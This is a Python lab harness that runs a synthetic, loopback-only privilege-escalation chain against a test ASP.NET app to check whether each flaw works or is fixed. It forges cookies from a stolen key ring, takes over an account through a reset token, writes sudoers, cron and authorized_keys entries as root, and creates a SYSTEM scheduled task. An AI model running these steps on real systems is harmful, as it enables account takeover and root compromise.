#!/usr/bin/env python3
"""R3 chain harness: R2 floor plus stock Data Protection key-ring theft -> forged Identity
Owner cookie, stock Identity password-reset token -> existing Owner takeover, and (root arm)
attacker-written sudoers/cron/authorized_keys consumed by stock sudo/cron/sshd.
Loopback only; every tenant, user, secret and key is SYNTH-* fabricated."""
import argparse, http.cookiejar, json, os, shutil, signal, stat, subprocess, sys, time, urllib.error, urllib.request
from collections import defaultdict

SVC_KEY = "SYNTH-SVC-KEY-001"
REVOKED_KEY = "SYNTH-SVC-KEY-REVOKED"
LEDGER_KEY = "SYNTH-LEDGER-KEY-001"
JWT_KEY = "SYNTH-JWT-SIGNING-KEY-0001-0002-0003"
JWT_ISSUER = "synth-issuer"
JWT_AUDIENCE = "synth-vault"

class Client:
    def __init__(self, base, headers=None):
        self.base = base
        self.headers = dict(headers or {})
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
    def req(self, method, path, body=None, headers=None):
        data = None
        h = dict(self.headers)
        h.update(headers or {})
        if body is not None:
            data = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
        r = urllib.request.Request(self.base + path, data=data, headers=h, method=method)
        try:
            resp = self.opener.open(r, timeout=25)
            return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

def jbody(text):
    try: return json.loads(text)
    except Exception: return {}

def wait_http(url, timeout=60):
    end = time.time() + timeout
    last = None
    while time.time() < end:
        try:
            with urllib.request.urlopen(url, timeout=3) as r:
                if r.status == 200: return True
        except Exception as e:
            last = repr(e); time.sleep(0.15)
    raise RuntimeError("wait_http failed %s: %s" % (url, last))

def run(cmd, timeout=120):
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)

def sudo(cmd, timeout=120):
    return run(["sudo", "-n"] + cmd, timeout)

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--dll", required=True)
    ap.add_argument("--port", type=int, default=5331)
    ap.add_argument("--label", required=True)
    ap.add_argument("--expect", choices=["rdg", "rdf", "fixed"], required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--workdir", required=True)
    ap.add_argument("--iters", type=int, default=25)
    ap.add_argument("--billing-port", type=int, default=5401)
    ap.add_argument("--ledger-port", type=int, default=5402)
    ap.add_argument("--vault-port", type=int, default=5403)
    ap.add_argument("--vault-dll", required=True)
    ap.add_argument("--downstream-script", required=True)
    ap.add_argument("--forger-dll", required=True)
    ap.add_argument("--sudo-app", action="store_true")
    ap.add_argument("--root-consumers", action="store_true")
    ap.add_argument("--windows-system", action="store_true")
    ap.add_argument("--labuser", default="eopr3lab")
    ap.add_argument("--dotnet", default=shutil.which("dotnet") or "dotnet")
    ap.add_argument("--python", default=sys.executable)
    a = ap.parse_args()
    base = f"http://127.0.0.1:{a.port}"
    db = os.path.join(a.workdir, "app.db")
    data = os.path.join(a.workdir, "data")
    os.makedirs(data, exist_ok=True)
    if os.path.exists(db): os.remove(db)
    counts = defaultdict(int)
    children = []
    app_proc = None
    root_cleanup = []
    try:
        env = dict(os.environ, DOTNET_CLI_TELEMETRY_OPTOUT="1", DOTNET_SKIP_FIRST_TIME_EXPERIENCE="1")
        vlog = open(os.path.join(a.workdir, "vault.log"), "w")
        children.append(subprocess.Popen([a.dotnet, a.vault_dll], env=dict(env, PORT=str(a.vault_port), LAB_JWT_KEY=JWT_KEY, LAB_JWT_ISSUER=JWT_ISSUER, LAB_JWT_AUDIENCE=JWT_AUDIENCE), stdout=vlog, stderr=subprocess.STDOUT, cwd=os.path.dirname(a.vault_dll)))
        dlog = open(os.path.join(a.workdir, "downstream.log"), "w")
        children.append(subprocess.Popen([a.python, a.downstream_script, "--billing-port", str(a.billing_port), "--ledger-port", str(a.ledger_port)], env=env, stdout=dlog, stderr=subprocess.STDOUT))
        for _ in range(100):
            try:
                s, _ = Client(f"http://127.0.0.1:{a.billing_port}").req("GET", "/billing/charge", headers={"X-Service-Key": SVC_KEY})
                s2, _ = Client(f"http://127.0.0.1:{a.vault_port}").req("GET", "/vault/meta")
                if s == 200 and s2 == 200: break
            except Exception:
                pass
            time.sleep(0.15)
        else:
            raise RuntimeError("downstream/vault did not start")

        appenv = dict(env, PORT=str(a.port), LAB_DB=db, LAB_DATA=data, LAB_ITERS=str(a.iters))
        alog = open(os.path.join(a.workdir, "app.log"), "w")
        def start_app():
            if a.sudo_app:
                cmd = ["sudo", "-n", "env"] + [f"{k}={appenv[k]}" for k in ("PORT", "LAB_DB", "LAB_DATA", "LAB_ITERS", "DOTNET_CLI_TELEMETRY_OPTOUT", "DOTNET_SKIP_FIRST_TIME_EXPERIENCE")] + [a.dotnet, a.dll]
            else:
                cmd = [a.dotnet, a.dll]
            return subprocess.Popen(cmd, env=appenv, stdout=alog, stderr=subprocess.STDOUT, cwd=os.path.dirname(a.dll))
        app_proc = start_app()
        wait_http(base + "/meta", 60)
        meta1 = json.loads(Client(base).req("GET", "/meta")[1])
        app_uid = meta1.get("uid"); app_user = meta1.get("user")
        for key, want in ((SVC_KEY, 200), ("wrong", 401), ("", 401)):
            s, _ = Client(f"http://127.0.0.1:{a.billing_port}").req("GET", "/billing/charge", headers={"X-Service-Key": key})
            counts[f"billing_ctrl_{'known' if key == SVC_KEY else ('wrong' if key == 'wrong' else 'none')}_{want}"] += s == want
        for key, want in ((LEDGER_KEY, 200), ("wrong", 401), ("", 401)):
            s, _ = Client(f"http://127.0.0.1:{a.ledger_port}").req("GET", "/ledger/admin", headers={"X-Ledger-Key": key})
            counts[f"ledger_ctrl_{'known' if key == LEDGER_KEY else ('wrong' if key == 'wrong' else 'none')}_{want}"] += s == want

        root = a.root_consumers and a.sudo_app and app_uid == 0 and os.name != "nt"
        if a.root_consumers and not root:
            counts["root_consumers_skipped_non_root"] += 1
        # verify the lab user exists and is not a sudoer yet
        if root:
            r = run(["id", a.labuser])
            counts["labuser_exists"] += r.returncode == 0
            sudo(["sh", "-c", "rm -f /etc/sudoers.d/eop-r3-* /etc/cron.d/eop-r3-cron /tmp/eop-r3-cron-proof"])

        last = {}
        win_diag = {}
        forged_cookie = None; forged_name = None; forged_alice = None
        for i in range(a.iters):
            member = f"member-{i:02d}@example.test"
            bd_email = f"backdoor-{i:02d}@example.test"
            mc = Client(base)
            s, _ = mc.req("POST", "/login", {"email": member, "password": "SynthPass!1"})
            counts["member_login_200"] += s == 200
            s, b = mc.req("GET", "/whoami"); w = jbody(b)
            counts["member_whoami_user"] += s == 200 and w.get("isOwner") is False

            # ---- R2 floor: anonymous/low-priv admin export, backdoor Owner, records, tenant, service ----
            ac = Client(base); s, b = ac.req("GET", "/admin/export")
            counts["anon_admin_export_status_401"] += s == 401
            counts["anon_admin_export_leaks_alpha"] += "SYNTH-ALPHA-SECRET-001" in b
            counts["anon_admin_export_handler_ran"] += '"tenants"' in b
            s, b = mc.req("GET", "/admin/export"); e = jbody(b)
            counts["member_admin_export_status_403"] += s == 403
            counts["member_admin_export_handler_ran"] += '"tenants"' in b
            counts["member_admin_export_leaks_service_key"] += "SYNTH-SVC-KEY-001" in b
            counts["member_admin_export_leaks_gamma_owner_key"] += "SYNTH-GAMMA-OWNERKEY-001" in b
            stolen_service_key = e.get("serviceKey") if e else None
            stolen_token = e.get("token") if e else None
            counts["stolen_service_key_obtained"] += stolen_service_key == SVC_KEY
            counts["stolen_jwt_obtained_from_export"] += bool(stolen_token)

            # ---- R3: Data Protection key ring + user metadata export (denied 403, handler runs) ----
            s, b = mc.req("GET", "/admin/dpkeys"); dpk = jbody(b)
            counts["dpkeys_status_403"] += s == 403
            keyxml = [k.get("xml", "") for k in (dpk.get("keys") or [])] if isinstance(dpk, dict) else []
            counts["dpkeys_key_files_leaked"] += len([x for x in keyxml if "<key" in x])
            counts["dpkeys_leaked"] += s == 403 and len([x for x in keyxml if "<key" in x]) >= 1 and bool(dpk.get("applicationName"))
            s, b = mc.req("GET", "/admin/users"); usr = jbody(b)
            counts["admin_users_status_403"] += s == 403
            users = usr.get("users") or []
            alice = next((u for u in users if u.get("email") == "alice@example.test"), None)
            victim = next((u for u in users if u.get("email") == "victim@example.test"), None)
            counts["admin_users_leak_alice"] += bool(alice and alice.get("id") and alice.get("securityStamp"))
            counts["admin_users_leak_victim"] += bool(victim and victim.get("id") and victim.get("securityStamp"))
            # attacker-side cookie forgery from the stolen key ring
            if a.expect in ("rdg", "rebuilt") and dpk.get("keys") and alice:
                fdir = os.path.join(a.workdir, f"forge-keys-{i:02d}")
                os.makedirs(fdir, exist_ok=True)
                for k in dpk["keys"]:
                    open(os.path.join(fdir, os.path.basename(k.get("file", "key.xml"))), "w").write(k.get("xml", ""))
                fr = run([a.dotnet, a.forger_dll, "--keys-dir", fdir, "--app-name", dpk.get("applicationName", ""), "--name-id", alice.get("id", ""), "--name", alice.get("email", ""), "--role", "Owner", "--stamp", alice.get("securityStamp", ""), "--cookie-name", dpk.get("cookieName", ".AspNetCore.Identity.Application")])
                fg = jbody(fr.stdout)
                counts["forger_roundtrip"] += fg.get("roundTrip") is True
                forged_cookie = fg.get("value"); forged_name = fg.get("cookieName"); forged_alice = alice
                counts["forged_cookie_obtained"] += bool(forged_cookie)
                if forged_cookie:
                    fc = Client(base, {"Cookie": f"{forged_name}={forged_cookie}"})
                    s, b = fc.req("GET", "/whoami"); fw = jbody(b)
                    counts["forged_whoami_alice_owner"] += s == 200 and fw.get("name") == "alice@example.test" and fw.get("isOwner") is True
                    s, _ = fc.req("GET", "/owner-only")
                    counts["forged_owner_only_200"] += s == 200
                    # tampered cookie control
                    tc = Client(base, {"Cookie": f"{forged_name}={forged_cookie[:-3] + ('AAA' if not forged_cookie.endswith('AAA') else 'BBB')}"})
                    ts, tb = tc.req("GET", "/owner-only")
                    counts["forged_tampered_cookie_rejected"] += ts != 200 and "OWNER_ONLY_OK" not in tb
                if i == 0:
                    # wrong-key control: a fresh unauthorised key ring with the same application name
                    wdir = os.path.join(a.workdir, "forge-wrong-keys")
                    if os.path.exists(wdir): shutil.rmtree(wdir)
                    wr = run([a.dotnet, a.forger_dll, "--keys-dir", wdir, "--app-name", dpk.get("applicationName", ""), "--name-id", alice.get("id", ""), "--name", alice.get("email", ""), "--role", "Owner", "--stamp", alice.get("securityStamp", ""), "--cookie-name", dpk.get("cookieName", ".AspNetCore.Identity.Application")])
                    wg = jbody(wr.stdout)
                    if wg.get("value"):
                        wc = Client(base, {"Cookie": f"{wg.get('cookieName')}={wg.get('value')}"})
                        ws, wb = wc.req("GET", "/owner-only")
                        counts["forged_wrong_key_cookie_rejected"] += ws != 200 and "OWNER_ONLY_OK" not in wb
            # ---- R3: stock Identity password-reset token for the existing victim Owner ----
            s, b = mc.req("GET", "/admin/reset-token?email=victim@example.test"); rt = jbody(b)
            counts["reset_token_status_403"] += s == 403
            counts["reset_token_obtained"] += s == 403 and bool(rt.get("ok")) and bool(rt.get("token"))
            newpw = "TakenPass!%02d" % i
            if rt.get("token"):
                s, b = Client(base).req("POST", "/reset-password", {"email": "victim@example.test", "token": rt["token"], "newPassword": newpw}); rr = jbody(b)
                counts["reset_password_applied"] += s == 200 and rr.get("reset") is True
                vc = Client(base); s, _ = vc.req("POST", "/login", {"email": "victim@example.test", "password": newpw})
                counts["victim_login_200"] += s == 200
                s, b = vc.req("GET", "/whoami"); vw = jbody(b)
                counts["victim_whoami_owner"] += s == 200 and vw.get("isOwner") is True and vw.get("name") == "victim@example.test"
                s, _ = vc.req("GET", "/owner-only")
                counts["victim_owner_only_200"] += s == 200
                # cross-user token control: victim token cannot reset alice
                s, b = Client(base).req("POST", "/reset-password", {"email": "alice@example.test", "token": rt["token"], "newPassword": "WrongUser!1"}); wr2 = jbody(b)
                counts["reset_token_wrong_user_rejected"] += wr2.get("reset") is False
            counts["reset_bad_token_rejected"] += Client(base).req("POST", "/reset-password", {"email": "victim@example.test", "token": "not-a-token", "newPassword": "BadToken!1"})[1].find('"reset":false') >= 0
            # ---- R2 floor continued ----
            s, b = mc.req("POST", "/admin/accounts", {"email": bd_email, "password": "SynthPass!1", "tenant": "gamma"}); bd = jbody(b)
            counts["create_backdoor_status_403"] += s == 403
            counts["create_backdoor_created"] += s == 403 and bd.get("created") is True
            bc = Client(base); s2, _ = bc.req("POST", "/login", {"email": bd_email, "password": "SynthPass!1"})
            counts["backdoor_login_200"] += s2 == 200
            s3, b3 = bc.req("GET", "/whoami"); w3 = jbody(b3)
            counts["backdoor_whoami_owner"] += s3 == 200 and w3.get("isOwner") is True
            s4, _ = bc.req("GET", "/owner-only")
            counts["backdoor_owner_only_200"] += s4 == 200
            s, b = mc.req("POST", "/admin/records", {"tenant": "beta", "name": "r3-rec", "value": f"beta-iter-{i:02d}"}); rr = jbody(b)
            counts["admin_record_status_403"] += s == 403
            counts["admin_record_applied"] += s == 403 and rr.get("applied") is True
            s, b = mc.req("GET", "/tenant/alpha"); tr = jbody(b)
            counts["tenant_alpha_read_status_403"] += s == 403
            counts["tenant_alpha_read_leaked"] += s == 403 and tr.get("secret") == "SYNTH-ALPHA-SECRET-001"
            s, b = mc.req("POST", "/tenant/alpha", {"tenant": "alpha", "name": "r3-rec", "value": f"alpha-iter-{i:02d}"}); tw = jbody(b)
            counts["tenant_alpha_write_status_403"] += s == 403
            counts["tenant_alpha_write_applied"] += s == 403 and tw.get("applied") is True
            s, b = ac.req("GET", "/service/export")
            counts["service_export_status_401"] += s == 401
            counts["service_export_handler_ran"] += '"gammaSecret"' in b
            counts["service_export_leaks_gamma_secret"] += "SYNTH-GAMMA-SECRET-001" in b
            s, b = ac.req("GET", "/service/export", headers={"X-Service-Key": REVOKED_KEY})
            counts["service_revoked_key_status_401"] += s == 401
            counts["service_revoked_key_handler_ran"] += '"gammaSecret"' in b
            s, b = Client(f"http://127.0.0.1:{a.billing_port}").req("GET", "/billing/charge", headers={"X-Service-Key": stolen_service_key} if stolen_service_key else {})
            counts["downstream_stolen_key_200"] += s == 200
            ledger_key = jbody(b).get("ledgerKey")
            s, b = Client(f"http://127.0.0.1:{a.ledger_port}").req("GET", "/ledger/admin", headers={"X-Ledger-Key": ledger_key} if ledger_key else {})
            counts["downstream_stolen_key_ledger_200"] += s == 200 and "SYNTH-LEDGER-SECRET-001" in b
            counts["downstream_no_key_billing_401"] += Client(f"http://127.0.0.1:{a.billing_port}").req("GET", "/billing/charge")[0] == 401
            counts["downstream_wrong_key_billing_401"] += Client(f"http://127.0.0.1:{a.billing_port}").req("GET", "/billing/charge", headers={"X-Service-Key": "wrong"})[0] == 401
            counts["downstream_wrong_ledger_401"] += Client(f"http://127.0.0.1:{a.ledger_port}").req("GET", "/ledger/admin", headers={"X-Ledger-Key": "wrong"})[0] == 401
            s, b = mc.req("GET", "/admin/token"); tok = jbody(b).get("token")
            counts["admin_token_status_403"] += s == 403
            counts["admin_token_obtained"] += bool(tok)
            vc2 = Client(f"http://127.0.0.1:{a.vault_port}")
            if tok:
                s, b = vc2.req("GET", "/vault/secret", headers={"Authorization": "Bearer " + tok})
                vb = jbody(b)
                counts["downstream_jwt_vault_200"] += s == 200 and vb.get("caller") == "partner-service" and vb.get("role") == "VaultReader"
                counts["downstream_jwt_leaks_vault_secret"] += "SYNTH-VAULT-SECRET-001" in b
            counts["downstream_jwt_no_token_401"] += vc2.req("GET", "/vault/secret")[0] == 401
            counts["downstream_jwt_wrong_token_401"] += vc2.req("GET", "/vault/secret", headers={"Authorization": "Bearer wrong"})[0] == 401
            s, b = mc.req("GET", f"/admin/files/write?name=proof-{i:02d}"); fw = jbody(b)
            counts["admin_file_write_status_403"] += s == 403
            counts["admin_file_write_wrote"] += s == 403 and fw.get("wrote") is True
            fpath = fw.get("path")
            if fpath and os.path.exists(fpath):
                st = os.stat(fpath)
                counts["admin_file_exists"] += 1
                if os.name != "nt":
                    counts["admin_file_mode_0600"] += stat.S_IMODE(st.st_mode) == 0o600
                    counts["admin_file_owner_is_app_uid"] += st.st_uid == app_uid
                    try:
                        with open(fpath, "rb") as fh: fh.read(16)
                        counts["admin_file_direct_read_by_request_user"] += 1
                    except PermissionError:
                        counts["admin_file_direct_read_denied"] += 1
            cmd_id = "whoami" if os.name == "nt" else "id -u"
            s, b = mc.req("POST", "/admin/jobs", {"cmd": cmd_id}); jb = jbody(b)
            counts["admin_job_id_status_403"] += s == 403
            if s == 403 and jb.get("ran") is True:
                counts["admin_job_id_ran"] += 1
                out = jb.get("stdout", "").strip()
                ident_ok = (out == str(app_uid)) if os.name != "nt" else (out.lower() == str(app_user).lower() or out.lower().endswith("\\" + str(app_user).lower()))
                counts["admin_job_ran_as_service_identity"] += ident_ok
                if os.name != "nt":
                    counts["admin_job_id_ran_as_os_uid0"] += (out == "0")
                else:
                    s5, b5 = mc.req("POST", "/admin/jobs", {"cmd": "whoami /groups"}); jb5 = jbody(b5)
                    g = jb5.get("stdout", "")
                    counts["admin_job_windows_admin_groups"] += (s5 == 403 and jb5.get("exit") == 0 and "S-1-5-32-544" in g and "S-1-16-12288" in g)
            if fpath:
                cmd_proof = fpath if os.name == "nt" else ('sh "' + fpath + '"')
                s, b = mc.req("POST", "/admin/jobs", {"cmd": cmd_proof}); jb = jbody(b)
                counts["admin_job_proof_status_403"] += s == 403
                counts["admin_job_proof_ran"] += s == 403 and jb.get("exit") == 0 and f"PWNED-proof-{i:02d}" in jb.get("stdout", "")
            s, b = mc.req("POST", "/admin/roles/grant", {"email": member, "role": "Owner"}); gr = jbody(b)
            counts["role_grant_status_403"] += s == 403
            counts["role_grant_applied"] += s == 403 and gr.get("granted") is True
            mc2 = Client(base); s2, _ = mc2.req("POST", "/login", {"email": member, "password": "SynthPass!1"})
            counts["member_relogin_200"] += s2 == 200
            s3, b3 = mc2.req("GET", "/whoami"); w3 = jbody(b3)
            counts["member_now_owner"] += s3 == 200 and w3.get("isOwner") is True
            s4, _ = mc2.req("GET", "/owner-only")
            counts["member_owner_only_200"] += s4 == 200
            lc = Client(base); s, _ = lc.req("POST", "/login", {"email": "alice@example.test", "password": "SynthPass!1"})
            counts["legit_owner_login_200"] += s == 200
            s, b = lc.req("GET", "/admin/export"); le = jbody(b)
            counts["legit_owner_export_200"] += s == 200
            recs = le.get("records") or []
            counts["legit_export_sees_last_beta"] += any(r.get("tenant") == "beta" and r.get("value") == f"beta-iter-{i:02d}" for r in recs)
            counts["legit_export_sees_last_alpha"] += any(r.get("tenant") == "alpha" and r.get("value") == f"alpha-iter-{i:02d}" for r in recs)

            # ---- R3: root-deployed OS consumers (sudo) ----
            if root:
                sudoer = f"/etc/sudoers.d/eop-r3-{i:02d}"
                sudo(["sh", "-c", f"rm -f {sudoer}; rm -f /run/sudo/ts/{a.labuser}"])
                run(["sudo", "-n", "su", "-s", "/bin/sh", a.labuser, "-c", "sudo -K"])
                pre = run(["sudo", "-n", "su", "-s", "/bin/sh", a.labuser, "-c", "sudo -n id -u"])
                counts["sudo_before_attack_failed"] += pre.returncode != 0
                s, b = mc.req("POST", "/admin/syswrite", {"path": sudoer, "content": f"{a.labuser} ALL=(ALL) NOPASSWD:ALL\n", "mode": "440"}); sw = jbody(b)
                counts["syswrite_sudoers_status_403"] += s == 403
                counts["syswrite_sudoers_wrote"] += s == 403 and sw.get("wrote") is True
                post = run(["sudo", "-n", "su", "-s", "/bin/sh", a.labuser, "-c", "sudo -n id -u"])
                counts["sudo_labuser_uid0_after"] += post.returncode == 0 and post.stdout.strip() == "0"
                sudo(["rm", "-f", sudoer])
            last = {"i": i, "serviceKey": stolen_service_key, "token": stolen_token, "ledgerKey": ledger_key,
                    "file": fpath, "member": member, "backdoor": bd_email, "beta": f"beta-iter-{i:02d}", "alpha": f"alpha-iter-{i:02d}",
                    "victim_new_password": newpw if rt.get("token") else last.get("victim_new_password"),
                    "forged_cookie": forged_cookie or last.get("forged_cookie"), "forged_name": forged_name or last.get("forged_name"),
                    "forged_alice": alice or last.get("forged_alice")}
        # ---- root consumers: cron + sshd (stock OS daemons), once ----
        if root:
            # a fresh low-privilege member (never granted Owner in the loop) performs the post-loop
            # stock-daemon writes, so cron/sshd evidence is not from a legitimate Owner session
            uc = Client(base); s, _ = uc.req("POST", "/login", {"email": "unpriv@example.test", "password": "SynthPass!1"})
            counts["post_lowpriv_login_200"] += s == 200
            s, b = uc.req("GET", "/whoami"); uw = jbody(b)
            counts["post_lowpriv_is_user"] += s == 200 and uw.get("isOwner") is False and uw.get("name") == "unpriv@example.test"
            # cron: write /etc/cron.d and wait for the real cron daemon to run it as root
            s, b = uc.req("POST", "/admin/syswrite", {"path": "/etc/cron.d/eop-r3-cron", "content": "* * * * * root /bin/sh -c 'id -u > /tmp/eop-r3-cron-proof'\n", "mode": "644"}); cw = jbody(b)
            counts["syswrite_cron_status_403"] += s == 403
            counts["syswrite_cron_wrote"] += s == 403 and cw.get("wrote") is True
            sudo(["sh", "-c", "pgrep -x cron >/dev/null 2>&1 || (command -v cron >/dev/null && (cron || service cron start) || true)"])
            proof = False
            for _ in range(80):
                try:
                    if open("/tmp/eop-r3-cron-proof").read().strip() == "0": proof = True; break
                except Exception: pass
                time.sleep(1)
            counts["cron_root_proof_uid0"] += proof
            sudo(["sh", "-c", "rm -f /etc/cron.d/eop-r3-cron /tmp/eop-r3-cron-proof"])
            # sshd: write /root/.ssh/authorized_keys through the denied handler, log in via real sshd
            key = os.path.join(a.workdir, "eop-r3-sshkey")
            wrong = os.path.join(a.workdir, "eop-r3-sshkey-wrong")
            for k in (key, wrong):
                for suf in ("", ".pub"):
                    try: os.remove(k + suf)
                    except Exception: pass
                run(["ssh-keygen", "-t", "ed25519", "-N", "", "-f", k, "-q"])
            pub = open(key + ".pub").read().strip()
            sudo(["mkdir", "-p", "/run/sshd"])
            sudo(["ssh-keygen", "-A"])
            # control: a different key is rejected before the authorized_keys write
            sudo(["rm", "-f", "/root/.ssh/authorized_keys"])
            sudo(["sh", "-c", "pkill -f 'sshd.*-p 2222' || true"])
            srv = subprocess.Popen(["sudo", "-n", "/usr/sbin/sshd", "-p", "2222", "-o", "PermitRootLogin=prohibit-password", "-o", "PasswordAuthentication=no", "-o", "PidFile=/tmp/eop-r3-sshd.pid"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(1.5)
            ssh_base = ["ssh", "-i", wrong, "-p", "2222", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "BatchMode=yes", "-o", "ConnectTimeout=6", "root@127.0.0.1", "id -u"]
            before = run(ssh_base)
            counts["sshd_wrong_key_rejected"] += before.returncode != 0
            s, b = uc.req("POST", "/admin/syswrite", {"path": "/root/.ssh/authorized_keys", "content": pub + "\n", "mode": "600"}); aw = jbody(b)
            counts["syswrite_authorized_keys_status_403"] += s == 403
            counts["syswrite_authorized_keys_wrote"] += s == 403 and aw.get("wrote") is True
            for _ in range(3):
                r = run(["ssh", "-i", key, "-p", "2222", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "BatchMode=yes", "-o", "ConnectTimeout=6", "root@127.0.0.1", "id -u"])
                counts["sshd_root_login_uid0"] += r.returncode == 0 and r.stdout.strip() == "0"
            sudo(["sh", "-c", "test -f /tmp/eop-r3-sshd.pid && kill $(cat /tmp/eop-r3-sshd.pid) 2>/dev/null || true; rm -f /root/.ssh/authorized_keys /tmp/eop-r3-sshd.pid"])

        # ---- R3: Windows stock Task Scheduler -> SYSTEM from an anonymous denied handler ----
        if a.windows_system and os.name == "nt":
            anon = Client(base)
            proof = os.path.join(a.workdir, "system-proof.txt")
            batch = os.path.join(a.workdir, "eop-r3-system-task.cmd")
            content = ("@echo off\r\n"
                       f'schtasks /create /tn EopR3System /tr "cmd /c whoami > {proof}" /sc once /st 00:00 /ru SYSTEM /f\r\n'
                       "schtasks /run /tn EopR3System\r\n")
            s, b = anon.req("POST", "/admin/syswrite", {"path": batch, "content": content}); wb = jbody(b)
            counts["win_system_syswrite_status_401"] += s == 401
            counts["win_system_syswrite_wrote"] += s == 401 and wb.get("wrote") is True
            s, b = anon.req("POST", "/admin/jobs", {"cmd": batch}); jb2 = jbody(b)
            win_diag = {"exit": jb2.get("exit"), "stdout": (jb2.get("stdout") or "")[:1000], "stderr": (jb2.get("stderr") or "")[:1000], "batch": batch}
            counts["win_system_job_status_401"] += s == 401
            counts["win_system_job_ran"] += s == 401 and jb2.get("ran") is True
            counts["win_system_task_created"] += s == 401 and ("SUCCESS" in (jb2.get("stdout") or "")) and ("EopR3System" in (jb2.get("stdout") or "") or "EopR3System" in (jb2.get("stderr") or ""))
            ok = False
            for _ in range(40):
                try:
                    txt = open(proof, encoding="utf-8", errors="replace").read().strip().lower()
                    if "nt authority\\system" in txt or txt.endswith("\\system"):
                        ok = True; break
                except Exception:
                    pass
                time.sleep(0.5)
            counts["win_system_proof_task_scheduler"] += ok
            anon.req("POST", "/admin/jobs", {"cmd": "schtasks /delete /tn EopR3System /f"})
            for f in (batch, proof):
                try: os.remove(f)
                except Exception: pass
        # ---- persistence across SIGKILL + restart ----
        pid_before = meta1.get("processId")
        if a.sudo_app:
            sudo(["kill", "-9", str(pid_before)])
            try: app_proc.wait(timeout=10)
            except Exception: pass
        else:
            app_proc.kill()
            try: app_proc.wait(timeout=10)
            except Exception: pass
        time.sleep(0.4)
        alog.close()
        alog = open(os.path.join(a.workdir, "app-restart.log"), "w")
        app_proc = start_app()
        wait_http(base + "/meta", 60)
        meta2 = json.loads(Client(base).req("GET", "/meta")[1])
        counts["restart_new_pid"] += meta2.get("processId") != pid_before
        for i in range(a.iters):
            member = f"member-{i:02d}@example.test"
            bd_email = f"backdoor-{i:02d}@example.test"
            mc = Client(base); s, _ = mc.req("POST", "/login", {"email": member, "password": "SynthPass!1"})
            counts["persist_member_login_200"] += s == 200
            s, b = mc.req("GET", "/whoami"); w = jbody(b)
            counts["persist_member_is_owner"] += s == 200 and w.get("isOwner") is True
            s, _ = mc.req("GET", "/owner-only")
            counts["persist_member_owner_only_200"] += s == 200
            bc = Client(base); s, _ = bc.req("POST", "/login", {"email": bd_email, "password": "SynthPass!1"})
            counts["persist_backdoor_login_200"] += s == 200
            s, b = bc.req("GET", "/whoami"); w = jbody(b)
            counts["persist_backdoor_is_owner"] += s == 200 and w.get("isOwner") is True
            s, _ = bc.req("GET", "/owner-only")
            counts["persist_backdoor_owner_only_200"] += s == 200
        # forged cookie survives restart with the persisted key ring
        if last.get("forged_cookie"):
            fc = Client(base, {"Cookie": f"{last.get('forged_name')}={last['forged_cookie']}"})
            s, b = fc.req("GET", "/whoami"); fw = jbody(b)
            counts["persist_forged_whoami_owner"] += s == 200 and fw.get("isOwner") is True
            counts["persist_forged_owner_only_200"] += fc.req("GET", "/owner-only")[0] == 200
        if last.get("victim_new_password"):
            vc = Client(base); s, _ = vc.req("POST", "/login", {"email": "victim@example.test", "password": last["victim_new_password"]})
            counts["persist_victim_login_200"] += s == 200
            s, b = vc.req("GET", "/whoami"); vw = jbody(b)
            counts["persist_victim_is_owner"] += s == 200 and vw.get("isOwner") is True
            counts["persist_victim_owner_only_200"] += vc.req("GET", "/owner-only")[0] == 200
        lc = Client(base); s, _ = lc.req("POST", "/login", {"email": "alice@example.test", "password": "SynthPass!1"})
        counts["persist_owner_login_200"] += s == 200
        s, b = lc.req("GET", "/admin/export"); le = jbody(b)
        counts["persist_export_200"] += s == 200
        recs = le.get("records") or []
        counts["persist_beta_last_mutation"] += any(r.get("tenant") == "beta" and r.get("value") == last.get("beta") for r in recs)
        counts["persist_alpha_last_mutation"] += any(r.get("tenant") == "alpha" and r.get("value") == last.get("alpha") for r in recs)
        if last.get("serviceKey"):
            s, b = Client(f"http://127.0.0.1:{a.billing_port}").req("GET", "/billing/charge", headers={"X-Service-Key": last["serviceKey"]})
            counts["persist_stolen_service_key_200"] += s == 200
            counts["persist_stolen_ledger_key_200"] += Client(f"http://127.0.0.1:{a.ledger_port}").req("GET", "/ledger/admin", headers={"X-Ledger-Key": last.get("ledgerKey") or ""})[0] == 200
        if last.get("token"):
            s, b = Client(f"http://127.0.0.1:{a.vault_port}").req("GET", "/vault/secret", headers={"Authorization": "Bearer " + last["token"]})
            counts["persist_jwt_vault_200"] += s == 200 and "SYNTH-VAULT-SECRET-001" in b
        fpath = last.get("file")
        if fpath and os.path.exists(fpath):
            st = os.stat(fpath)
            counts["persist_file_exists"] += 1
            if os.name != "nt":
                counts["persist_file_mode_0600"] += stat.S_IMODE(st.st_mode) == 0o600
                counts["persist_file_owner_is_app_uid"] += st.st_uid == meta2.get("uid")
                try:
                    with open(fpath, "rb") as fh: fh.read(16)
                    counts["persist_file_direct_read_by_request_user"] += 1
                except PermissionError:
                    counts["persist_file_direct_read_denied"] += 1
        mc = Client(base); s, _ = mc.req("POST", "/login", {"email": last.get("member", "member-00@example.test"), "password": "SynthPass!1"})
        cmd_id = "whoami" if os.name == "nt" else "id -u"
        s, b = mc.req("POST", "/admin/jobs", {"cmd": cmd_id}); jb = jbody(b)
        counts["persist_job_ran_after_restart"] += s == 200 and jb.get("ran") is True
        out2 = jb.get("stdout", "").strip()
        ident2 = (out2 == str(meta2.get("uid"))) if os.name != "nt" else (out2.lower() == str(meta2.get("user")).lower() or out2.lower().endswith("\\" + str(meta2.get("user")).lower()))
        counts["persist_job_uid_after_restart"] += ident2
        counts["persist_owner_can_job_200"] += s == 200
        summary = {
            "label": a.label, "expect": a.expect, "dll": a.dll, "iterations": a.iters,
            "framework": meta1.get("framework"), "os": meta1.get("os"), "uid": meta1.get("uid"),
            "user": meta1.get("user"), "generatedTypeCount": meta1.get("generatedTypeCount"),
            "pid_before": pid_before, "pid_after": meta2.get("processId"),
